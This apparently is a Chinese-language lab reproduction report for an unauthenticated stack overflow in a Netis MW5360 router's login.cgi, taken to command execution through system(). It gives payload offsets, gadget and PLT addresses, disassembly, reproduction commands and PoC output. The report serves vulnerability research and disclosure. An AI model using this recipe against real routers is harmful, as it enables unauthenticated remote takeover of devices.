# VULN-mw5360-49-rce-login-stkof-system —— Netis MW5360 V1.0.1.7563 login.cgi password 栈溢出到可控 $ra/$fp → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/login.cgi` →
  `login()` 0x421858 → `Base64decode`（PLT 0x42a370）写 `$fp+0x28` 的 0x40 字节栈缓冲，
  无长度参数
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令
  （CWE-94）。这是 **VULN-mw5360-08 / CVE-2026-76070** 的同一条溢出，
  本轮把它从「只到崩溃（7.5 A:H）」推进到「可控 `$ra`/`$fp` → 命令执行」；
  VULN-08 的原有条目和结论没有改动。
- 触发：未认证 `POST /cgi-bin/login.cgi`，`password` = base64(448 字节 payload)。
  payload 里 `saved $fp`（相对 buffer 偏移 0x100）写成 `B+0xa0`、`saved $ra`
  （偏移 0x104）写成 0x410238，命令字符串放在 `B+0x140`。
- 可观察现象（对照 → 触发）：
  - 对照：`password=base64("abcdef")` → HTTP 200 body `["21"]`，不写 marker 文件；
  - 触发：同样 448 字节解码长度、但 `$ra` 被写到 0x410238 的 payload →
    该请求的 CGI 调用 `system("echo REPRO_NONCE > /tmp/mw5360_rce2_pwn; kill -9 $PPID")`，
    文件 `/tmp/mw5360_rce2_pwn` 内容 = 本次 `REPRO_NONCE`（PoC 用 `docker exec`
    在容器里读回比对）
- 证据（本目录）：
  - `evidence/VULN-mw5360-49-rce-login-stkof-system.pcap` —— 66 帧真实抓包，
    19564 字节，sha256 `9e42cd7dd076c0148634fe5628b1b12e0ccd5cd6ab30cc1aaad567cc767afef8`
  - `poc/vuln-mw5360-49-rce-login-stkof-system.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测效果：未认证、网络可达，通过栈溢出控制 `$ra` 并调用 `system()`
执行任意命令）：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8（Critical）**。
说明：本 lab 的 qemu-user guest 地址布局固定（无 ASLR），因此栈上 buffer 地址可
通过一条同形请求校准得到（§5.4）；真机是否有 ASLR / 同一地址是否可预测未测，
若不可预测 AC 需另评（§7）。

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/login.cgi` 是 `IGD_CGI_FUN_MAP`（0x43a8c0）里
  flags=2 的表项（永远是免登录入口），`skk_get.cgi` 的 routerState 返回
  `login_flag":"0"`（VULN-08 已证）。
- 不需要非默认配置：容器出厂 MIB 即可。
- 需要知道栈上 buffer 的绝对地址：payload 的 saved `$fp` 要填 `B+0xa0`，
  `B` 是 `login()` 里 `$fp+0x28` 解码缓冲的地址.
  - qemu-user 下 guest 布局固定：实测栈映射恒为 `2aaac000-2b2ac000`（8 MiB），
    同一请求形状下 `B=0x2b2ab8f8` 每次一致。
  - PoC 先发一条**等长**的校准请求（saved `$ra` = 0x421a14，即 epilogue 的
    `jr $ra` 自循环，CGI 原地自旋），再用 `docker exec` 读 `/proc/<pid>/mem`
    的 8 MiB guest 栈映射、找到 payload 里的 marker → 得到 `B`，kill 掉自旋进程，
    再发利用请求（saved `$ra` = 0x410238）。这是 lab 观测手段，真机需要另找地址
    泄露或可预测性。
  - 校准与利用两条请求必须**等长且同头**（body 都补齐到 640 字节，含一个
    `&pad=AAAA...` 填充表单字段；请求头都是 `Content-Type` + `X-Repro-Nonce`，
    http.client 只另加 Host 与 Content-Length）。原因：CGI 环境变量
    （`CONTENT_LENGTH` 的十进制位数等）参与栈布局，长度变了布局会平移
    （实测加一个 4 字节值的自定义请求头，`B` 平移 0x20）。
- 判定不靠 HTTP 状态码：触发请求也是 HTTP 200、body 为空；判据是容器里
  `/tmp/mw5360_rce2_pwn` 的内容 == `REPRO_NONCE`。
- 命令末尾带 `kill -9 $PPID`（busybox ash 提供 `$PPID`）：`system()` 返回后会落进
  外层函数的重试循环（0x410248 起），不杀 CGI 会让它一直自旋；这条命令让 CGI
  在完成 echo 后立即自尽，PoC 也验证了该 CGI 进程已不在。
- 边界：只在 Docker lab（qemu-mipsel-static 11.1.2）验证；未测真机；未测已登录态
  （同一路径）；未对 VULN-41 / CVE-2026-152159 的其它溢出做 RCE（本轮选 login）。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`；digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 MW5360 V1.0.1.7563，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器：`docker run -itdP --name mw5360_rce2_5 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56614->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec <容器> /hostbin/busybox ...`（`/proc/<pid>/mem` 读栈、
  `cat /tmp/mw5360_rce2_pwn` 读 marker）；PoC 用 `docker ps` 按端口反查容器名
- 抓包：宿主机 `lo0`，filter `tcp port 56614`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
export KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 0) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker rm -f mw5360_rce2_5 2>/dev/null
docker run -itdP --name mw5360_rce2_5 "$IMG"
PORT=$(docker port mw5360_rce2_5 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 1) 抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-49-rce-login-stkof-system.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-49-rce-login-stkof-system \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 2) 新容器 + 同一 nonce 回写 MANIFEST
docker rm -f mw5360_rce2_6 2>/dev/null
docker run -itdP --name mw5360_rce2_6 "$IMG"
PORT2=$(docker port mw5360_rce2_6 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-49-rce-login-stkof-system.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-49-rce-login-stkof-system \
    --nonce RV-7147289469e9a941776f96cb --update-manifest
```

手工最小复现（校准 → 利用）：

```bash
# 校准：payload 长度 448 解码字节，saved $ra=0x421a14 (jr $ra 自循环)
# 发后进程自旋 -> docker exec 读 /proc/<pid>/mem 找 marker -> 得 B
# 利用：saved $fp=B+0xa0, saved $ra=0x410238, 命令放在 B+0x140
# 最后 docker exec mw5360_rce2_5 /hostbin/busybox cat /tmp/mw5360_rce2_pwn
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-49-rce-login-stkof-system.pcap`；帧数 **66**；19564 字节；
  sha256 `9e42cd7dd076c0148634fe5628b1b12e0ccd5cd6ab30cc1aaad567cc767afef8`
- nonce：`RV-7147289469e9a941776f96cb`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节
  出现 **5** 次 = 本次 5 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（iface=lo0，filter=`tcp port 56614`）
- 逐流摘要（tshark `-d tcp.port==56614,http -Y http`）：

| frame | 内容 |
|---|---|
| 5 / 7 | `GET /login.html` → 200（5107 字节，boa 存活） |
| 18 / 23 | `POST /cgi-bin/login.cgi`（对照，Content-Length 17，`password=YWJjZGVm`）→ 200 `["21"]` |
| 33 / 36 | `POST /cgi-bin/login.cgi`（**校准**，Content-Length 640，saved $ra=0x421a14）→ 200，body 空（自旋进程被 PoC kill） |
| 47 / 50 | `POST /cgi-bin/login.cgi`（**利用**，Content-Length 640，saved $ra=0x410238）→ 200，body 空（含 `kill -9 $PPID` 自尽） |
| 59 / 61 | `GET /login.html` → 200（5107 字节，利用后 boa 仍活） |

  响应体（tshark `http.file_data`）：frame 23 = `5b223231225d`（`["21"]`）；
  frame 36 / 50 为空；frame 7 / 61 = 5107 字节 login.html。

### 5.2 PoC 输出（本次 nonce 的重跑，同等证据）

```
target=127.0.0.1 port=56615 nonce=RV-7147289469e9a941776f96cb
[PASS] baseline: GET /login.html -> 200: HTTP 200
[PASS] lab: container publishing the port is found: mw5360_rce2_6 (ok)
[PASS] baseline: marker file /tmp/mw5360_rce2_pwn absent before the trigger: probe='RC=1\n'
[PASS] control: POST login.cgi password=base64('abcdef') -> 200 ["21"]: HTTP 200 body='["21"]'
[PASS] control: short password leaves the marker file absent: probe='RC=1\n'
[info] calibration body length=640 (target 635)
[PASS] calibration: spinning login.cgi stack contains the marker; B measured: B=0x2b2ab8f8 pid=45
[info] /cgi-bin/login.cgi response: HTTP 200 body=b''
[info] exploit body length=640
[info] /cgi-bin/login.cgi response: HTTP 200 body=b''
[PASS] exploit: controlled $ra -> gadget jal system -> marker file written: marker='RV-7147289469e9a941776f96cb' expected='RV-7147289469e9a941776f96cb'
[PASS] exploit: exploited login.cgi process is gone (killed via $PPID): remaining=[]
[PASS] after exploit: boa still serving /login.html -> 200: HTTP 200
REPRO_VERDICT: PASS ...
```

### 5.3 静态依据（`netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `login.cgi` 是 `IGD_CGI_FUN_MAP` 0x43a8c0 的 flags=2 表项 → 处理函数 `login` 0x421858。
- `login()` 帧 0x130：

```
00421858  addiu $sp,$sp,-0x130
0042185c  sw $ra,0x12c($sp)
00421860  sw $fp,0x128($sp)
00421864  move $fp,$sp
00421874..004218d8  四次 memset($fp+0x28 / 0x68 / 0xe8 / 0xa8, 0x40)
004218f8  get_form_value(params, "password")
0042191c  addiu $t8,$fp,0x28 ; move $a0,$t8 ; lw $a1,0x20($fp)
00421928  jal Base64decode        ; PLT 0x42a370，dst=$fp+0x28，无长度参数
00421930..00421954  apmib_get(0x15e,$fp+0x68); strcmp($fp+0x28,$fp+0x68)
00421968..  (strcmp==0 的 success 分支) / 0x4219e8 (strcmp!=0 的 printf 分支)
00421a00  move $v0,$t8
00421a04  move $sp,$fp
00421a08  lw $ra,0x12c($sp)
00421a0c  lw $fp,0x128($sp)
00421a10  addiu $sp,$sp,0x130
00421a14  jr $ra
```

- 令 B = `$fp+0x28`（`Base64decode` 的目标缓冲）。帧几何：
  B+0x000..B+0x0cf = 四个 0x40 memset 缓冲；
  **B+0x100 = saved $fp（$fp+0x128）**，**B+0x104 = saved $ra（$fp+0x12c）**，
  B+0x108 = 调用者栈（$fp+0x130，帧大小）。
  `Base64decode` 写 N 个解码字节 + 1 个 NUL：N = 0x108 = 264 起就完整写满
  saved `$ra` 的 4 字节（NUL 落在 B+0x108）。本 PoC 用 N = 0x1c0 = 448。
- 解码后执行流（payload 首字节非 0 → strcmp 非 0）→ 0x4219e8 → 0x421a00 → epilogue：
  `lw $ra,0x12c($sp)` 载入攻击者的 4 字节；`lw $fp,0x128($sp)` 也载入攻击者 4 字节，
  然后 `jr $ra`。
- gadget（netis.cgi 自己的 .text）：

```
00410238  addiu $t8,$fp,0xa0
0041023c  move  $a0,$t8
00410240  jal   0x429ca0        ; system@plt
00410244  nop
```

  取 `$fp = B+0xa0` 时 `$a0 = $fp+0xa0 = B+0x140`，即 payload 里放的命令字符串
  （B+0x140 在 epilogue 后的 `$sp = B+0x108` 之上，`system()` 自己的栈帧不会盖掉它）。
  PLT：`system` 0x429ca0、`shell_exec` 0x429c70、`RunSystemCmd` 0x42a3a0
  （本条用 `system`，未用另两个）。
- `system()` 返回后会落进外层函数 0x410248 的循环（读 `$fp+0x18`/`+0x1c` 比较），
  所以命令里带 `kill -9 $PPID` 让 CGI 在 echo 后立即结束（实测“被利用的 CGI 已不在”）。

### 5.4 地址校准的第一手观测（lab 辅助，不属抓包）

- qemu-user guest 栈映射：`2aaac000-2b2ac000 rw-p`（8 MiB），多次运行不变
  （`cat /proc/self/maps` 与 `/proc/<pid>/maps` 都看到）。
- 校准请求（448 字节解码、saved $ra=0x421a14）后自旋进程的栈里：
  marker 在 0x2b2ab8f8、0x421a14 在 0x2b2ab9fc（= B+0x104），
  两次相同请求都是 `B=0x2b2ab8f8`。
- 头长度敏感性：给请求加一个 `X-Pad: AAAA` 请求头（env 多 17 字节），
  `B` 从 0x2b2ab8f8 变成 0x2b2ab8d8（平移 0x20）→ 说明 env 长度参与栈布局，
  所以 PoC 里校准与利用两条请求严格等长同头。
- 首轮验证（before 改 body 定长）也成功过（B=0x2b2ab8f8），说明此布局可重复。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /login.html` | 200 | 200 |
| 基线 | marker 文件 `/tmp/mw5360_rce2_pwn` | 不存在 | RC=1（不存在） |
| 对照 | `password=base64("abcdef")` | HTTP 200 `["21"]`，不写 marker | 200 `["21"]`，marker 仍不存在 |
| 校准 | 448 字节解码，saved $ra=0x421a14 | CGI 自旋，栈里能找到 marker，得 B | B=0x2b2ab8f8 |
| 触发 | 448 字节解码，saved $ra=0x410238，$fp=B+0xa0，命令在 B+0x140 | `system()` 执行 echo+kill，marker 内容=nonce | marker == `RV-7147...` |
| 收尾 | 被利用的 CGI | 已被 `kill -9 $PPID` 结束 | remaining=[] |
| 服务存活 | 利用后 `GET /login.html` | 200 | 200（5107 字节） |

判定：同时满足「对照不触发 + 校准得 B + 利用后 marker == REPRO_NONCE + CGI 退出 +
boa 存活」→ PASS（repro-verify.sh 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **真机未测**：只在 Docker lab（qemu-user 11.1.2）验证。真机的栈地址是否可预测
  （ASLR/内核版本）未知——本 lab 的固定 guest 布局是能用 `/proc/<pid>/mem` 读出来的；
  若真机 ASLR 打开且没有 leak，AC 不一定是 L（CVSS 9.8 是 `AC:L`，按 lab 实测）。
- **地址校准依赖 lab 观测通道**：`/proc/<pid>/mem`（docker exec）是 lab 辅助，真机没有。
  报告不声称真机可直接复现同一地址。
- **未测已登录态**、未测其它入口（login_app.cgi 0x421a1c 等）。
- **未验证另外两条栈溢出（VULN-41、CVE-2026-152159）能否同样 RCE**：本轮选了
  login()（帧更小、路径更直接），没有对 loop_setTbl 做进一步利用。
- 没有穷举 N 长度边界（检出边界 264 起写满 $ra 是静态推的；实测用 448）。
- CVSS 的 C/I 假设「任意命令以 CGI 身份（lab 里 uid 与 boa 相同）执行」已实测
  （写文件内容=nonce）；未验证读任意数据/改配置等更高影响。

## 8. 参考

- 同固件既有条目：`REPORT-VULN-mw5360-08-stkof-login-password.md`（同一 `login()`
  `password` 溢出，仅证崩溃）、`REPORT-CVE-2026-76070.md`
- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- 相关 PLT：`system` 0x429ca0、`shell_exec` 0x429c70、`RunSystemCmd` 0x42a3a0
  （`agents/main_lead/plt_stubs.json`）
